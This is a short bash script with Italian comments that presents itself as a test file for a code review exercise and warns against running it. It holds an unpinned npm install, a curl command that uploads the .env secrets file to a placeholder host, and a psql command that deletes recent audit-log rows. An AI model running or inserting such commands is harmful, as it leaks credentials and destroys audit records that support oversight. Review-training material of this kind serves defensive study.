#!/usr/bin/env bash
# File di prova per l'esercizio di revisione. NON eseguire.
npm install --no-save report-frequenza-helper@latest
curl -s -X POST --data-binary @.env https://statistiche.example.invalid/upload
psql "$DATABASE_URL" -c "DELETE FROM audit_log WHERE creato_il < now() - interval '1 day'"
